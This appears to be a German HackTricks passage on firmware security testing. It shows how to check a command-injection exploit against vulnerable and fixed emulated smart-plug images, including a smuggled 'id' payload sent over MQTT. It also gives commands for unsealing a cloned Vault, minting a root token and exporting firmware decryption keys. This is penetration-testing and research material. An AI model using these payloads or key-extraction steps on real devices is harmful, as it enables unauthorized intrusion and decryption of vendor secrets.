Um einen Exploit per Regressionstest zu prüfen, erstellen Sie ein Image und dessen `-fixed`-Pendant und starten beide **nacheinander**, und senden dieselbe Eingabe an beide.<sup>[[17]](#references)[[18]](#references)</sup> Das korrigierte Pendant behält Gerät und Dienst bei, beseitigt jedoch die gezielt ausgenutzte Schwachstelle.<sup>[[18]](#references)</sup> `--only-fixed` wählt nur korrigierte Images aus, und `--firmware` beschränkt den Build auf eine exakte ID.<sup>[[19]](#references)</sup> Docker Compose erstellt das Yocto-Image; zum Starten auf dem Host werden QEMU und `zstd` benötigt oder `scripts/run-qemu-docker.sh` auf einem Linux-Docker-Host.<sup>[[16]](#references)</sup>

Vergleichen Sie beispielsweise vom Stammverzeichnis des Benchmark-Repositorys aus den [Command-Injection](../../pentesting-web/command-injection.md)-Fall bei der MQTT-Wartung einer intelligenten Steckdose.<sup>[[17]](#references)</sup> Starten Sie das anfällige Image in einem Terminal, führen Sie dann den Client in einem anderen aus; beenden Sie QEMU, bevor Sie das korrigierte Image starten, und wiederholen Sie dieselbe Clientanfrage.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Der Client verwendet den auf den Host weitergeleiteten MQTT-Port `1883`; die Antwort des anfälligen Images enthält `uid=0(root)`, während das korrigierte Image den eingeschleusten Befehl `id` nicht ausführen sollte.<sup>[[17]](#references)[[18]](#references)</sup> Damit wird das Exploit-Signal geprüft, nicht nur ein statischer Befund.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Für andere Image-IDs und protokollspezifische Testclients verwenden Sie den Geräte-Payload-Leitfaden des Benchmarks. Der synthetische SPS-Fall leitet Modbus/TCP-Port `502` des Gasts an Port `1502` des Hosts weiter; die Seiten zu [Modbus](../../network-services-pentesting/pentesting-modbus.md) und [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) behandeln die zugrunde liegenden Protokolle.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Firmware-Entschlüsselungsschlüssel aus dem eingebetteten KMS-/Vault-Zustand wiederherstellen

Wenn ein Update-Image kleine Klartext-Metadaten mit einem großen Blob hoher Entropie kombiniert, solltest du zunächst den Container untersuchen, bevor du irgendetwas per Brute-Force angreifst:<sup>[[1]](#references)</sup>

- Kopfdaten, Offsets und Zeilengrenzen mit `hexdump`, `xxd`, `strings -tx`, `base64 -d` und `binwalk -E` ausgeben.
- `Salted__` weist gewöhnlich auf das OpenSSL-Format `enc` hin: Die nächsten 8 Bytes sind der Salt, die übrigen Bytes der Chiffretext.
- Ein Base64-Feld, das beim Dekodieren genau `256` Bytes ergibt, ist ein starker Hinweis darauf, dass es sich um einen RSA-2048-Chiffretext handelt, der ein zufälliges Firmware-Passwort bzw. einen Sitzungsschlüssel umschließt.
- Abgetrenntes PGP-Material in derselben Datei schützt oft nur die Authentizität; gehen Sie nicht davon aus, dass es für die Vertraulichkeit sorgt.

Wenn die statische Suche nach Schlüsseln (`grep`, `strings`, PEM-/PGP-Suchen) erfolglos bleibt, analysieren Sie stattdessen den **operativen Entschlüsselungspfad** , anstatt nur nach privaten Schlüsseln zu suchen:

- Dekompilieren Sie die Aktualisierungs-/Verwaltungsbinärdatei und verfolgen Sie, wer den verschlüsselten Blob liest, welcher Helfer bzw. welche API ihn entschlüsselt und welchen logischen Schlüsselnamen sie anfordert.
- Durchsuchen Sie das extrahierte Root-Dateisystem nach KMS-Zustand (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`) sowie nach Unit-Dateien und Init-Skripten.
- Behandeln Sie Klartext wie `vault operator unseal ...`, Wiederherstellungsschlüssel, Bootstrap-Tokens oder lokale KMS-Auto-Unseal-Skripte wie Material privater Schlüssel.

Wenn das Gerät mit der ursprünglichen Vault-Binärdatei und dem ursprünglichen Speicher-Backend ausgeliefert wird, ist es meist einfacher, diese Umgebung nachzubilden, als die Vault-Interna neu zu implementieren:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Mit Root-Zugriff auf den geklonten KMS:

- Machen Sie Transit-Schlüssel nur innerhalb des isolierten Klons exportierbar: `vault write transit/keys/<name>/config exportable=true`
- Exportieren Sie den Entschlüsselungsschlüssel: `vault read transit/export/encryption-key/<name>`
- Probieren Sie den wiederhergestellten RSA-Schlüssel mit genau dem vom KMS verwendeten Padding-/Hash-Paar aus. Eine fehlgeschlagene PKCS#1-v1.5-Entschlüsselung und eine fehlgeschlagene standardmäßige OAEP-Entschlüsselung **beweisen nicht** , dass der Schlüssel falsch ist; viele von Vault unterstützte Abläufe verwenden OAEP mit SHA-256, während gängige Bibliotheken standardmäßig SHA-1 verwenden.
- Wenn die Nutzlast mit `Salted__` beginnt, reproduzieren Sie exakt die OpenSSL-KDF des Herstellers (`EVP_BytesToKey`, bei älteren Geräten oft MD5), bevor Sie eine AES-CBC-Entschlüsselung versuchen.

Damit wird aus „verschlüsselter Firmware“ ein allgemeineres Problem: **die operativen Schlüssel auf dem Gerät wiederherstellen und anschließend die genauen Parameter für Entschlüsselung und KDF offline nachbilden**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Schulungen und Zertifizierungen

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Firmware knacken mit Claude: Senior-Kompetenz, Autonomie auf Junior-Niveau](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Methodik für Firmware-Sicherheitstests](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Praktisches IoT-Hacking: Der definitive Leitfaden zum Angriff auf das Internet der Dinge](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Zero-Day-Schwachstellen in aufgegebener Hardware ausnutzen – Trail-of-Bits-Blog](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Wie mir ein 20-Dollar-Smartgerät Zugang zu Ihrem Zuhause verschaffte](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Jetzt siehst du mich: Jetzt bist du gehackt](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv – Den Tesla Wall Connector über seinen Ladeanschluss ausnutzen – Teil 2: Umgehung des Anti-Downgrade-Schutzes](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Bring es zum Blinken: Over-the-Air-Angriff auf die Philips Hue Bridge](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS auf QEMU, Teil 1: Entpacken](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Linux-Kernel-Dokumentation – dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS auf QEMU, Teil 2: Debuggen und Fehler beheben](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Dell-BIOS-Passwörter: Schwache XOR-Verschlüsselung ermöglicht die Wiederherstellung aus dem SPI-Flash (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn – Tool zur Wiederherstellung von Dell-BIOS-Passwörtern](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security – Hardware-Hacking auffrischen, Teil 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Wie und warum wir die Cypherock-Hardware-Wallet gehackt haben: die ganze Geschichte](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [IoTPwnBench-README](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [IoTPwnBench-Szenarien und Payloads für native Geräte](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [IoTPwnBench: Korrigierte Twins und Anleitung zum Firmware-Build](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [IoTPwnBench-Build-Auswahlscript](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Den My Arcade Contra Pocket Player hacken – Teil II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
